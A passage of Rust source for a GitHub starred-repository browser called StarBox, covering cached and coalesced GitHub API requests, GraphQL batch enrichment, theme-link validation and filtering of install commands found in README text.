                let _ = std::fs::set_permissions(&dir,
                    std::fs::Permissions::from_mode(0o700));
            }
            // Unique tmp per call: concurrent saves must not interleave.
            static SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
            let seq = SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
            let tmp = dir.join(format!("cache.json.tmp-{}-{seq}", std::process::id()));
            // Create 0600 from the start (no world-readable window).
            let mut opts = std::fs::OpenOptions::new();
            opts.write(true).create(true).truncate(true);
            #[cfg(unix)]
            {
                use std::os::unix::fs::OpenOptionsExt;
                opts.mode(0o600);
            }
            use std::io::Write;
            if let Ok(mut f) = opts.open(&tmp) {
                if f.write_all(text.as_bytes()).is_ok() {
                    let _ = std::fs::rename(&tmp, dir.join("cache.json"));
                } else {
                    let _ = std::fs::remove_file(&tmp);
                }
            }
        }
    }
}

/// Identical concurrent GETs wait on the first request instead of stampeding
/// GitHub (and each other) for the same URL and token.
struct Flight {
    result: Mutex<Option<Result<(Value, Option<u32>), (u16, String)>>>,
    ready: Condvar,
}
fn flights() -> &'static Mutex<HashMap<String, Arc<Flight>>> {
    static FLIGHTS: OnceLock<Mutex<HashMap<String, Arc<Flight>>>> = OnceLock::new();
    FLIGHTS.get_or_init(|| Mutex::new(HashMap::new()))
}
struct FlightLeader { key: String, flight: Arc<Flight>, finished: bool }
impl FlightLeader {
    fn complete(mut self, result: Result<(Value, Option<u32>), (u16, String)>)
        -> Result<(Value, Option<u32>), (u16, String)> {
        *self.flight.result.lock().unwrap_or_else(|e| e.into_inner()) = Some(result.clone());
        self.finished = true;
        self.flight.ready.notify_all();
        flights().lock().unwrap_or_else(|e| e.into_inner()).remove(&self.key);
        result
    }
}
impl Drop for FlightLeader {
    fn drop(&mut self) {
        if self.finished { return; }
        *self.flight.result.lock().unwrap_or_else(|e| e.into_inner()) =
            Some(Err((500, "Request was interrupted.".to_string())));
        self.finished = true;
        self.flight.ready.notify_all();
        flights().lock().unwrap_or_else(|e| e.into_inner()).remove(&self.key);
    }
}

/// Last page number from GitHub's `Link` header, e.g.
/// `<...?per_page=100&page=2>; rel="next", <...?per_page=100&page=9>; rel="last"`.
fn link_last_page(header: &str) -> Option<u32> {
    header.split(',').find_map(|part| {
        if !part.contains("rel=\"last\"") { return None; }
        let bytes = part.as_bytes();
        let mut from = 0;
        while let Some(pos) = part[from..].find("page=") {
            let at = from + pos;
            if at == 0 || matches!(bytes[at - 1], b'?' | b'&' | b'<') {
                let digits: String = part[at + 5..].chars().take_while(|c| c.is_ascii_digit()).collect();
                return digits.parse::<u32>().ok().filter(|n| *n > 0);
            }
            from = at + 5;
        }
        None
    })
}

/// Upstream bodies are untrusted size-wise: cap JSON reads well under
/// ureq's 10 MB default (a starred page / GraphQL batch is far smaller).
const MAX_JSON_BYTES: u64 = 8 * 1024 * 1024;
fn read_json_capped(resp: &mut ureq::http::Response<ureq::Body>, limit: u64)
    -> Result<Value, ureq::Error> {
    resp.body_mut().with_config().limit(limit).read_json::<Value>()
}

fn github_error_message(resp: &mut ureq::http::Response<ureq::Body>, code: u16) -> String {
    // Surface GitHub's own message (SSO enforcement, validation, abuse…)
    // instead of a bare status code. Error bodies are tiny; cap hard.
    match read_json_capped(resp, 64 * 1024) {
        Ok(v) => match v.get("message").and_then(|m| m.as_str()) {
            Some(m) if !m.is_empty() => format!("GitHub: {m} (HTTP {code})"),
            _ => format!("GitHub API error {code}."),
        },
        Err(_) => format!("GitHub API error {code}."),
    }
}

fn github_get(url: &str, token: Option<&str>, star_json: bool, deadline: Option<Instant>)
    -> Result<Value, (u16, String)> {
    github_get_full(url, token, star_json, false, deadline).map(|(body, _)| body)
}

/// Same as github_get, plus the Link header's last page (paginated endpoints
/// only). `force` revalidates a fresh ETag entry with If-None-Match instead
/// of serving it (force-refresh). Identical concurrent calls share one flight.
fn github_get_full(url: &str, token: Option<&str>, star_json: bool, force: bool,
    deadline: Option<Instant>) -> Result<(Value, Option<u32>), (u16, String)> {
    let key = etag_key(url, token);
    let fresh = {
        let mut map = etag_cache().lock().unwrap_or_else(|e| e.into_inner());
        match map.get_mut(&key) {
            Some(e) if !force && e.at.elapsed() < CACHE_TTL => {
                e.used = Instant::now();
                Some((Arc::clone(&e.body), e.last_page))
            }
            _ => None,
        }
    };
    if let Some((body, last_page)) = fresh {
        return Ok(((*body).clone(), last_page));
    }

    enum FlightRole { Wait(Arc<Flight>), Lead(FlightLeader) }
    let role = {
        // Claiming leadership and checking for an existing flight happen under
        // the same lock, so identical requests cannot start two leaders.
        let mut map = flights().lock().unwrap_or_else(|e| e.into_inner());
        if let Some(flight) = map.get(&key).cloned() {
            FlightRole::Wait(flight)
        } else {
            let flight = Arc::new(Flight { result: Mutex::new(None), ready: Condvar::new() });
            map.insert(key.clone(), Arc::clone(&flight));
            FlightRole::Lead(FlightLeader { key: key.clone(), flight, finished: false })
        }
    };
    let leader = match role {
        FlightRole::Wait(flight) => {
            let mut guard = flight.result.lock().unwrap_or_else(|e| e.into_inner());
            loop {
                if let Some(result) = guard.clone() { return result; }
                guard = flight.ready.wait(guard).unwrap_or_else(|e| e.into_inner());
            }
        }
        FlightRole::Lead(leader) => leader,
    };
    // A previous leader may have filled the cache just before we took over.
    if !force {
        let fresh = {
            let mut map = etag_cache().lock().unwrap_or_else(|e| e.into_inner());
            match map.get_mut(&key) {
                Some(e) if e.at.elapsed() < CACHE_TTL => {
                    e.used = Instant::now();
                    Some((Arc::clone(&e.body), e.last_page))
                }
                _ => None,
            }
        };
        if let Some((body, last_page)) = fresh {
            return leader.complete(Ok(((*body).clone(), last_page)));
        }
    }

    let accept = if star_json {
        "application/vnd.github.star+json"
    } else {
        "application/vnd.github+json"
    };
    let agent = agent();
    let result = (|| -> Result<(Value, Option<u32>), (u16, String)> {
        let mut cached_etag = {
            let map = etag_cache().lock().unwrap_or_else(|e| e.into_inner());
            map.get(&key).map(|e| e.etag.clone())
        };
        loop {
            let timeout = match deadline {
                Some(d) => remaining_timeout(d)?,
                None => CALL_TIMEOUT,
            };
            let mut request = agent
                .get(url)
                .config()
                .timeout_global(Some(timeout))
                .build()
                .header("User-Agent", concat!("StarBox/", env!("CARGO_PKG_VERSION")))
                .header("Accept", accept)
                .header("X-GitHub-Api-Version", "2022-11-28");
            if let Some(t) = token {
                request = request.header("Authorization", &format!("Bearer {}", t.trim()));
            }
            if let Some(etag) = &cached_etag {
                request = request.header("If-None-Match", etag);
            }

            let mut resp = request
                .call()
                .map_err(|e| {
                    if deadline.is_some_and(|d| Instant::now() >= d) {
                        (504, DEADLINE_MSG.to_string())
                    } else {
                        (502, format!("Could not reach api.github.com: {e}"))
                    }
                })?;
            let code = resp.status().as_u16();
            let resp_last = resp.headers().get("link")
                .and_then(|v| v.to_str().ok()).and_then(link_last_page);
            if code == 304 {
                let hit = {
                    let mut map = etag_cache().lock().unwrap_or_else(|e| e.into_inner());
                    map.get_mut(&key).map(|e| {
                        let now = Instant::now();
                        e.at = now;
                        e.used = now;
                        if resp_last.is_some() { e.last_page = resp_last; }
                        (Arc::clone(&e.body), e.last_page)
                    })
                };
                if let Some((body, last_page)) = hit {
                    return Ok(((*body).clone(), last_page));
                }
                if cached_etag.is_some() {
                    // Cached copy vanished between request and 304: retry
                    // unconditionally instead of returning an empty result.
                    cached_etag = None;
                    continue;
                }
                return Err((502, "GitHub sent a 304 but StarBox had no cached copy. Try again.".to_string()));
            }
            if (200..300).contains(&code) {
                let etag = resp.headers().get("etag")
                    .and_then(|v| v.to_str().ok()).map(String::from);
                let body = read_json_capped(&mut resp, MAX_JSON_BYTES)
                    .map_err(|e| (502, format!("GitHub sent something unreadable: {e}")))?;
                if let Some(etag) = etag {
                    etag_put(key.clone(), etag, body.clone(), resp_last);
                    save_etag_cache();
                }
                return Ok((body, resp_last));
            }
            let remaining = resp
                .headers()
                .get("x-ratelimit-remaining")
                .and_then(|v| v.to_str().ok())
                .unwrap_or("?")
                .to_string();
            let msg = match code {
                404 => "Not found on GitHub (check the username / repo name).".to_string(),
                401 => "GitHub rejected that token. It may be expired. Paste a new one in the sidebar under GitHub Token, or clear it to go tokenless.".to_string(),
                403 | 429 if remaining == "0" => {
                    let reset = resp.headers().get("x-ratelimit-reset")
                        .and_then(|v| v.to_str().ok())
                        .and_then(|v| v.parse::<i64>().ok())
                        .map(|epoch| {
                            let now = std::time::SystemTime::now()
                                .duration_since(std::time::UNIX_EPOCH)
                                .map(|d| d.as_secs() as i64).unwrap_or(0);
                            let mins = ((epoch - now).max(0) + 59) / 60;
                            format!(" It resets in about {mins} minute(s).")
                        })
                        .unwrap_or_default();
                    format!("GitHub API rate limit hit.{reset} Open GitHub Token in the sidebar and click \"Create a token on GitHub\" to raise the limit from 60 to 5,000 requests/hour.")
                }
                403 | 429 => {
                    // Secondary rate limit or abuse detection: retry-after present.
                    let retry = resp.headers().get("retry-after")
                        .and_then(|v| v.to_str().ok()).map(String::from);
                    match retry {
                        Some(secs) => format!("GitHub rate limit hit (secondary). Retry in about {secs} second(s), or add a token under GitHub Token in the sidebar."),
                        None => github_error_message(&mut resp, code),
                    }
                }
                _ => github_error_message(&mut resp, code),
            };
            return Err((code, msg));
        }
    })();
    leader.complete(result)
}


/// GET a GitHub endpoint as raw text (for README markdown).
fn github_get_text(url: &str, token: Option<&str>, accept: &str, deadline: Option<Instant>)
    -> Result<String, (u16, String)> {
    let agent = agent();
    let timeout = match deadline {
        Some(d) => remaining_timeout(d)?,
        None => CALL_TIMEOUT,
    };
    let mut request = agent
        .get(url)
        .config()
        .timeout_global(Some(timeout))
        .build()
        .header("User-Agent", concat!("StarBox/", env!("CARGO_PKG_VERSION")))
        .header("Accept", accept)
        .header("X-GitHub-Api-Version", "2022-11-28");
    if let Some(tok) = token {
        request = request.header("Authorization", &format!("Bearer {}", tok.trim()));
    }
    let mut resp = request
        .call()
        .map_err(|e| {
            if deadline.is_some_and(|d| Instant::now() >= d) {
                (504, DEADLINE_MSG.to_string())
            } else {
                (502, format!("Could not reach api.github.com: {e}"))
            }
        })?;
    let code = resp.status().as_u16();
    if (200..300).contains(&code) {
        // Cap at 1 MB: only a 6k excerpt + install-command scan use this,
        // so a multi-MB README shouldn't be buffered whole. The limit
        // truncates rather than erroring.
        resp.body_mut().with_config().limit(1024 * 1024).read_to_string()
            .map_err(|e| (502, format!("GitHub sent something unreadable: {e}")))
    } else {
        Err((code, github_error_message(&mut resp, code)))
    }
}

// ---------- vscodethemes.com theme links ----------

/// Turn a pasted vscodethemes.com theme page link into the URL of its JSON
/// data. Only that host is accepted, and only the theme page path is kept;
/// the site's JSON endpoint carries the workbench colors, so no HTML has to
/// be parsed. Everything else is rejected before any network call is made.
fn vscodethemes_link(link: &str) -> Result<String, (u16, String)> {
    let err = || (400u16, "Paste a theme page link from vscodethemes.com, like https://vscodethemes.com/e/sainnhe.gruvbox-material/gruvbox-material-dark.".to_string());
    let s = link.trim();
    let lower = s.to_ascii_lowercase();
    let rest = if lower.starts_with("https://") { &s[8..] }
        else if lower.starts_with("http://") { &s[7..] }
        else { return Err(err()); };
    // Drop query and fragment: only the path selects the theme.
    let rest = rest.split(['?', '#']).next().unwrap_or("");
    let (host, path) = rest.split_once('/').ok_or_else(err)?;
    if !matches!(host.to_ascii_lowercase().as_str(), "vscodethemes.com" | "www.vscodethemes.com") {
        return Err(err());
    }
    let path = path.trim_end_matches('/');
    let mut parts = path.split('/');
    if parts.next() != Some("e") { return Err(err()); }
    let ext = parts.next().ok_or_else(err)?;
    let theme = parts.next().ok_or_else(err)?;
    if parts.next().is_some() { return Err(err()); }
    let seg_ok = |x: &str| !x.is_empty() && x.len() <= 100 && !x.starts_with('.')
        && !x.contains("..")
        && x.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b'~'));
    if !seg_ok(ext) || !ext.contains('.') || !seg_ok(theme) { return Err(err()); }
    Ok(format!("https://vscodethemes.com/e/{ext}/{theme}?_data=routes%2Fe.%24slug.%24theme"))
}

/// Pick the selected theme's color data out of a vscodethemes.com JSON response.
fn theme_link_from_body(body: &Value) -> Result<Value, (u16, String)> {
    let not_found = || (404u16, "That theme was not found on vscodethemes.com.".to_string());
    let theme = body.pointer("/results/extensions/0/theme")
        .filter(|t| t.as_object().map(|o| !o.is_empty()).unwrap_or(false))
        .ok_or_else(not_found)?;
    Ok(json!({"theme": theme}))
}

/// Fetch a theme's colors from vscodethemes.com. Runs only when the user
/// submits a vscodethemes.com link; no GitHub token or other user data is sent.
fn theme_from_link(link: &str) -> Result<Value, (u16, String)> {
    let target = vscodethemes_link(link)?;
    let mut resp = agent()
        .get(&target)
        .header("User-Agent", concat!("StarBox/", env!("CARGO_PKG_VERSION")))
        .header("Accept", "application/json")
        .call()
        .map_err(|_| (502, "Could not reach vscodethemes.com. Check your connection and try again.".to_string()))?;
    let code = resp.status().as_u16();
    // The site answers 204 (empty) or 404 when the theme does not exist.
    if code == 204 || code == 404 {
        return Err((404, "That theme was not found on vscodethemes.com.".to_string()));
    }
    if !(200..300).contains(&code) {
        return Err((502, format!("vscodethemes.com answered with HTTP {code}. Try again later.")));
    }
    let body = read_json_capped(&mut resp, 1024 * 1024)
        .map_err(|_| (502, "vscodethemes.com sent something unreadable.".to_string()))?;
    theme_link_from_body(&body)
}

/// Pull likely install commands out of README text.
fn detect_install_commands(readme: &str) -> Vec<String> {
    const PREFIXES: &[&str] = &[
        "brew install", "cargo install", "docker run", "docker pull",
        "npm install -g", "npm i -g", "pip install", "pipx install",
        "go install", "apt install", "apt-get install", "pacman -S",
        "yay -S", "paru -S", "flatpak install", "snap install",
        "gem install", "composer require", "winget install", "scoop install",
        "choco install", "nix-env -i", "uv tool install", "deno install",
    ];
    // The character after the prefix must be a word boundary (whitespace or
    // end) — "docker runway" and "brew installfoo" are prose, not commands.
    // Exception: combined short flags, e.g. "nix-env -iA nixpkgs.x" and
    // "pacman -Syu", where flag letters attach to a -x prefix.
    let boundary = |prefix: &str, rest: &str| -> bool {
        if rest.is_empty() || rest.starts_with(char::is_whitespace) {
            return true;
        }
        let flag_prefix = prefix.rsplit(' ').next()
            .map(|w| w.len() == 2 && w.starts_with('-')).unwrap_or(false);
        flag_prefix && {
            let flags: usize = rest.chars().take_while(|c| c.is_ascii_alphabetic()).count();
            flags > 0 && rest[flags..].chars().next()
                .map(|c| c.is_whitespace()).unwrap_or(true)
        }
    };
    let mut out: Vec<String> = Vec::new();
    for line in readme.lines() {
        let clean = line.trim().trim_start_matches(['$', '>', '#', ' ', '`']);
        // "sudo apt install x" is the same command with a prefix.
        let candidate = clean.strip_prefix("sudo ")
            .map(|r| r.trim_start()).unwrap_or(clean);
        for prefix in PREFIXES {
            // Never surface a command with shell metacharacters — READMEs are
            // untrusted and this ends up behind a Copy button.
            let safe = !clean.contains([';', '&', '|', '$', '`', '>', '<', '(', ')', '{', '}', '\\', '\n']);
            if safe && clean.len() < 160 {
                if let Some(rest) = candidate.strip_prefix(prefix) {
                    if boundary(prefix, rest) {
                        let cmd = clean.trim_end_matches('`').to_string();
                        if !out.contains(&cmd) {
                            out.push(cmd);
                        }
                    }
                }
            }
        }
        if out.len() >= 6 {
            break;
        }
    }
    out
}

/// GET /api/detail?repo=owner/repo — README excerpt, latest release, install commands.
fn detail(repo_ref: &str, token: Option<&str>, cache: &Cache, deadline: Instant) -> Result<Value, (u16, String)> {
    let name = parse_repo_ref(repo_ref)
        .ok_or((400, "Use ?repo=owner/repo".to_string()))?;
    let cache_key = etag_key(&format!("detail:{}", name.to_lowercase()), token);
    if let Some(v) = cached(cache, &cache_key) {
        return Ok(v);
    }

    // README and latest release are independent: fetch both together so an
    // uncached drawer opens after one round trip instead of two.
    let readme_url = format!("https://api.github.com/repos/{name}/readme");
    let release_url = format!("https://api.github.com/repos/{name}/releases/latest");
    let (readme_result, release_result) = std::thread::scope(|scope| {
        let readme = scope.spawn(|| github_get_text(&readme_url, token, "application/vnd.github.raw+json", Some(deadline)));
        let release = scope.spawn(|| github_get(&release_url, token, false, Some(deadline)));
        (
            readme.join().unwrap_or_else(|_| Err((500, "README fetch failed.".to_string()))),
            release.join().unwrap_or_else(|_| Err((500, "Release fetch failed.".to_string()))),
        )
    });
    // A 404 README just means no README; rate limits / missing repos are real
    // errors and must not be cached as an empty success.
    let readme = match readme_result {
        Ok(text) => text,
        Err((404, _)) => String::new(),
        Err(e) => return Err(e),
    };
    let install = detect_install_commands(&readme);
    // Excerpt: first ~6,000 bytes, cut at a line boundary (char-boundary safe).
    let excerpt = if readme.len() > 6000 {
        let end = readme.floor_char_boundary(6000);
        let cut = readme[..end].rfind('\n').unwrap_or(end);
        format!("{}\n\n…", &readme[..cut])
    } else {
        readme.clone()
    };

    let release_ok = matches!(&release_result, Ok(_)) || matches!(&release_result, Err((404, _)));
    if readme.is_empty() && matches!(&release_result, Err((404, _))) {
        // No README and no releases: verify the repo exists at all before
        // returning (and caching) an empty success for a bogus name.
        github_get(&format!("https://api.github.com/repos/{name}"), token, false, Some(deadline))?;
    }
    let release_error = match &release_result {
        Err((code, msg)) if *code != 404 => Some(msg.clone()),
        _ => None,
    };
    let release = release_result
    .ok()
    .map(|r| {
        json!({
            "tag": r.get("tag_name").and_then(|v| v.as_str()).unwrap_or(""),
            "name": r.get("name").and_then(|v| v.as_str()).unwrap_or(""),
            "published_at": r.get("published_at").and_then(|v| v.as_str()).unwrap_or(""),
            "url": r.get("html_url").and_then(|v| v.as_str()).unwrap_or(""),
        })
    });

    let out = json!({
        "full_name": name,
        "clone_url": format!("https://github.com/{name}.git"),
        "readme_excerpt": excerpt,
        "install_commands": install,
        "release": release,
        "release_error": release_error,
    });
    if release_ok {
        store(cache, cache_key, out.clone());
    }
    Ok(out)
}

fn cached(cache: &Cache, key: &str) -> Option<Value> {
    let value = {
        let mut map = cache.lock().ok()?;
        let entry = map.get_mut(key)?;
        if entry.at.elapsed() >= CACHE_TTL { return None; }
        entry.used = Instant::now();
        Arc::clone(&entry.value)
    };
    Some((*value).clone())
}

fn store(cache: &Cache, key: String, value: Value) {
    let size = json_size(&value);
    if size > MAX_CACHE_BYTES { return; }
    let Ok(mut map) = cache.lock() else { return; };
    map.retain(|_, e| e.at.elapsed() < CACHE_TTL);
    map.remove(&key);
    let mut total: usize = map.values().map(|e| e.size).sum();
    while !map.is_empty()
        && (map.len() >= MAX_CACHE_ENTRIES || total.saturating_add(size) > MAX_CACHE_BYTES)
    {
        let oldest = map.iter().min_by_key(|(_, e)| e.used).map(|(k, _)| k.clone());
        let Some(k) = oldest else { break; };
        if let Some(removed) = map.remove(&k) { total = total.saturating_sub(removed.size); }
    }
    let now = Instant::now();
    map.insert(key, CacheEntry { at: now, used: now, value: Arc::new(value), size });
}

/// GET /api/starred?user=NAME — every repo that user has starred, enriched.
fn starred(user: &str, token: Option<&str>, cache: &Cache, refresh: bool, deadline: Instant) -> Result<Value, (u16, String)> {
    let user = user.trim().trim_start_matches('@');
    if user.is_empty() || user.len() > 39 || user.starts_with('-') || user.ends_with('-')
        || !user.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
    {
        return Err((400, "Enter a valid GitHub username.".into()));
    }
    let cache_key = etag_key(&format!("starred:{}", user.to_lowercase()), token);
    if !refresh {
        if let Some(v) = cached(cache, &cache_key) {
            return Ok(v);
        }
    }

    // Absorb one page into `repos`; true means the page was full (100 items).
    fn absorb_page(data: &Value, repos: &mut Vec<Repo>) -> Result<bool, (u16, String)> {
        let Some(items) = data.as_array() else {
            return Err((502, "GitHub sent an unexpected response shape.".to_string()));
        };
        for item in items {
            // star+json wraps each repo: {starred_at, repo: {...}}
            if let Some(repo) = item.get("repo") {
                let starred_at = item.get("starred_at").and_then(|v| v.as_str()).map(String::from);
                repos.push(to_repo(repo, starred_at));
            } else {
                repos.push(to_repo(item, None));
            }
        }
        Ok(items.len() >= 100)
    }
    let page_url = |page: u32| format!(
        "https://api.github.com/users/{user}/starred?per_page=100&page={page}&sort=created&direction=desc"
    );
    let mut repos: Vec<Repo> = Vec::new();

    // Page 1 tells us how many pages exist (Link rel="last"). The other pages
    // are fetched in small parallel batches instead of all at once, so large
    // catalogs stay under GitHub's rate limits. Without a Link header, pages
    // go one at a time.
    let (first, link_last) = github_get_full(&page_url(1), token, true, refresh, Some(deadline))?;
    let mut full = absorb_page(&first, &mut repos)?;
    let total = link_last.map_or(MAX_STARRED_PAGES, |last| last.min(MAX_STARRED_PAGES));
    let mut truncated = link_last.is_some_and(|last| last > MAX_STARRED_PAGES);
    let mut next_page = 2;
    while full && next_page <= total {
        if Instant::now() >= deadline {
            if repos.is_empty() { return Err((504, DEADLINE_MSG.to_string())); }
            return Ok(json!({
                "source": format!("starred by @{user}"),
                "count": repos.len(),
                "truncated": truncated,
                "partial": true,
                "errors": [{"input": "pages", "error": DEADLINE_MSG}],
                "repos": repos,
            }));
        }
        let end = if link_last.is_some() {
            (next_page + STARRED_PAGE_BATCH - 1).min(total)
        } else {
            next_page
        };
        let batch: Vec<(u32, Result<Value, (u16, String)>)> = std::thread::scope(|scope| {
            let handles: Vec<_> = (next_page..=end)
                .map(|page| {
                    let url = page_url(page);
                    scope.spawn(move || github_get_full(&url, token, true, refresh, Some(deadline)).map(|(v, _)| v))
                })
                .collect();
            handles.into_iter().zip(next_page..=end)
                .map(|(h, page)| (page, h.join().unwrap_or_else(|_| Err((500, "page fetch crashed".to_string())))))
                .collect()
        });
        next_page = end + 1;
        for (page, result) in batch {
            let data = match result {
                Ok(d) => d,
                Err(e) if !repos.is_empty() => {
                    // Keep what we have; a transient page failure shouldn't
                    // discard hundreds of fetched stars.
                    let out = json!({
                        "source": format!("starred by @{user}"),
                        "count": repos.len(),
                        "truncated": truncated,
                        "partial": true,
                        "errors": [{"input": format!("page {page}"), "error": e.1}],
                        "repos": repos,
                    });
                    return Ok(out);
                }
                Err(e) => return Err(e),
            };
            full = absorb_page(&data, &mut repos)?;
            if !full {
                break;
            }
            if page == MAX_STARRED_PAGES && link_last.is_none() {
                truncated = true; // no Link header; a full last page means there may be more
            }
        }
    }

    let out = json!({
        "source": format!("starred by @{user}"),
        "count": repos.len(),
        "truncated": truncated,
        "repos": repos,
    });
    store(cache, cache_key, out.clone());
    Ok(out)
}

/// GraphQL batch fetch: ~50 repos per request when a token is present,
/// vs one REST call each.
/// - Done: repos fetched; `not_found` = null aliases (the only authoritative
///   missing signal — renames resolve under the new full_name); `fill` =
///   names a failed chunk never reached, for REST to fill individually;
///   `stopped` = auth/rate-limit message after earlier chunks succeeded.
/// - Fatal: auth/rate-limit before any progress — REST would repeat it
///   hundreds of times, so fail fast with GitHub's message instead.
/// - Unavailable: GraphQL unusable before any progress; caller does REST.
enum GraphqlOutcome {
    Done { repos: Vec<Repo>, not_found: Vec<String>, fill: Vec<String>, stopped: Option<String> },
    Fatal(u16, String),
    Unavailable,
}
fn enrich_graphql(names: &[String], token: &str, deadline: Instant, cache: &Cache) -> GraphqlOutcome {
    let mut out: Vec<Repo> = Vec::new();
    let mut missing: Vec<String> = Vec::new();
    let mut fill: Vec<String> = Vec::new();
    let chunks: Vec<&[String]> = names.chunks(50).collect();
    for (ci, chunk) in chunks.iter().enumerate() {
        let chunk = *chunk;
        // On a non-fatal chunk failure: keep progress, REST-fill the rest.
        macro_rules! chunk_failed {
            () => {{
                if out.is_empty() && missing.is_empty() {
                    return GraphqlOutcome::Unavailable;
                }
                for rest in &chunks[ci..] {
                    fill.extend(rest.iter().cloned());
                }
                return GraphqlOutcome::Done { repos: out, not_found: missing, fill, stopped: None };
            }};
        }
        // Fatal auth/rate limit: keep earlier chunks as partial results; with
        // no progress yet, fail the whole request so the caller sees the code.
        macro_rules! fatal_stop {
            ($code:expr, $msg:expr) => {{
                let msg = $msg;
                if out.is_empty() && missing.is_empty() {
                    return GraphqlOutcome::Fatal($code, msg);
                }
                return GraphqlOutcome::Done {
                    repos: out, not_found: missing, fill: Vec::new(), stopped: Some(msg),
                };
            }};
        }
        let timeout = match remaining_timeout(deadline) {
            Ok(t) => t,
            Err(_) => chunk_failed!(),
        };
        let Some(query) = enrich_query(chunk) else { chunk_failed!(); };
        let agent = agent();
        let mut resp = match agent
            .post("https://api.github.com/graphql")
            .config()
            .timeout_global(Some(timeout))
            .build()
            .header("User-Agent", concat!("StarBox/", env!("CARGO_PKG_VERSION")))
            .header("Authorization", &format!("Bearer {}", token.trim()))
            .send_json(json!({"query": query}))
        {
            Ok(r) => r,
            Err(_) => chunk_failed!(),
        };
        let code = resp.status().as_u16();
        if code == 401 {
            fatal_stop!(401,
                "GitHub rejected that token. It may be expired. Paste a new one in the sidebar under GitHub Token, or clear it to go tokenless.".to_string());
        }
        if code == 403 || code == 429 {
            let msg = github_error_message(&mut resp, code);
            fatal_stop!(code, msg);
        }
        if code != 200 {
            chunk_failed!();
        }
        let body: Value = match read_json_capped(&mut resp, MAX_JSON_BYTES) {
            Ok(b) => b,
            Err(_) => chunk_failed!(),
        };
        // GraphQL-level auth/rate errors can arrive with HTTP 200.
        if let Some(errors) = body.get("errors").and_then(|e| e.as_array()) {
            for e in errors {
                let kind = e.get("type").and_then(|t| t.as_str()).unwrap_or("");
                let msg = e.get("message").and_then(|m| m.as_str()).unwrap_or("");
                if kind == "RATE_LIMITED" || msg.to_lowercase().contains("rate limit") {
                    fatal_stop!(403, format!("GitHub API rate limit hit. {msg}"));
                }
                if msg.contains("Bad credentials") {
                    fatal_stop!(401,
                        "GitHub rejected that token. It may be expired. Paste a new one in the sidebar under GitHub Token, or clear it to go tokenless.".to_string());
                }
            }
        }
        let Some(data) = body.get("data").filter(|d| !d.is_null()) else {
            chunk_failed!();
        };
        // Only explicit nulls mean missing. A response with absent aliases
        // is incomplete and needs the same fallback as a failed request.
        if (0..chunk.len()).any(|i| data.get(format!("r{i}")).is_none()) { chunk_failed!(); }
        collect_enrich_rows(chunk, data, token, cache, &mut out, &mut missing);
    }
    GraphqlOutcome::Done { repos: out, not_found: missing, fill, stopped: None }
}

fn enrich_query(chunk: &[String]) -> Option<String> {
    let mut query = String::from("query {");
    for (i, name) in chunk.iter().enumerate() {
        let (owner, repo) = name.split_once('/')?;
        query.push_str(&format!(
            " r{i}: repository(owner: {owner:?}, name: {repo:?}) {{ databaseId nameWithOwner name description url homepageUrl stargazerCount forkCount isArchived isFork pushedAt createdAt updatedAt openIssues: issues(first: 1, states: [OPEN]) {{ totalCount }} primaryLanguage {{ name }} licenseInfo {{ spdxId }} owner {{ login avatarUrl }} repositoryTopics(first: 20) {{ nodes {{ topic {{ name }} }} }} }}"
        ));
    }
    query.push('}');
    Some(query)
}

// Match by query slot. GitHub can resolve a requested name to a new owner.
fn collect_enrich_rows(chunk: &[String], data: &Value, token: &str, cache: &Cache,
    out: &mut Vec<Repo>, missing: &mut Vec<String>) {
    for (i, name) in chunk.iter().enumerate() {
        let Some(r) = data.get(format!("r{i}")).filter(|v| !v.is_null()) else {
            missing.push(name.clone());
            continue;
        };
        let topics: Vec<String> = r
            .pointer("/repositoryTopics/nodes")
            .and_then(|v| v.as_array())
            .map(|a| a.iter()
                .filter_map(|n| n.pointer("/topic/name").and_then(|t| t.as_str()).map(String::from))
                .collect())
            .unwrap_or_default();
        // Normalize into the REST shape to_repo already understands.
        let rest = json!({
            "id": r.get("databaseId").cloned().unwrap_or(json!(0)),
            "full_name": r.get("nameWithOwner").cloned().unwrap_or(json!("")),
            "name": r.get("name").cloned().unwrap_or(json!("")),
            "description": r.get("description").cloned().unwrap_or(json!("")),
            "html_url": r.get("url").cloned().unwrap_or(json!("")),
            "homepage": r.get("homepageUrl").cloned().unwrap_or(json!("")),
            "stargazers_count": r.get("stargazerCount").cloned().unwrap_or(json!(0)),
            "forks_count": r.get("forkCount").cloned().unwrap_or(json!(0)),
            "open_issues_count": r.pointer("/openIssues/totalCount").cloned().unwrap_or(json!(0)),
            "updated_at": r.get("updatedAt").cloned().unwrap_or(json!("")),
            "archived": r.get("isArchived").cloned().unwrap_or(json!(false)),
            "fork": r.get("isFork").cloned().unwrap_or(json!(false)),
            "pushed_at": r.get("pushedAt").cloned().unwrap_or(json!("")),
            "created_at": r.get("createdAt").cloned().unwrap_or(json!("")),
            "language": r.pointer("/primaryLanguage/name").cloned().unwrap_or(json!("")),
            "license": {"spdx_id": r.pointer("/licenseInfo/spdxId").cloned().unwrap_or(json!(""))},
            "owner": {
                "login": r.pointer("/owner/login").cloned().unwrap_or(json!("")),
                "avatar_url": r.pointer("/owner/avatarUrl").cloned().unwrap_or(json!("")),
            },
            "topics": topics,
        });
        // Cache the normalized repo so later REST lookups and repeated
        // enrich calls can skip GitHub.
        if let Some(full) = rest.get("full_name").and_then(|v| v.as_str()) {
            if !full.is_empty() {
                let key = etag_key(&format!("repo:{}", full.to_lowercase()), Some(token));
                store(cache, key, rest.clone());
            }
        }
        out.push(to_repo(&rest, None));
    }
}

/// Shape of the POST /api/releases reply. `auth` says whether a GitHub token
/// was available for this call (stored header token or env token), so the UI
/// knows if its tokenless daily cap applies. `stopped` is null, or the
/// GitHub error that made the server skip the remaining batches; its `fatal`
/// flag is true for auth/rate-limit stops, false for a timeout.
fn releases_reply(out: Vec<Value>, invalid: usize, truncated: usize, auth: bool,
    stopped: Option<(u16, String)>) -> Value {
    json!({
        "releases": out,
        "invalid": invalid,
        "truncated": truncated,
        "auth": auth,
        "stopped": stopped.map(|(code, message)| {
            let fatal = fatal_github_status(code, &message);
            json!({"code": code, "message": message, "fatal": fatal})
        })
    })
}

/// POST /api/releases {"repos": ["owner/repo", ...]} — latest release per repo.
fn releases(body: &str, token: Option<&str>, deadline: Instant) -> Result<Value, (u16, String)> {
    let parsed: Value = serde_json::from_str(body)
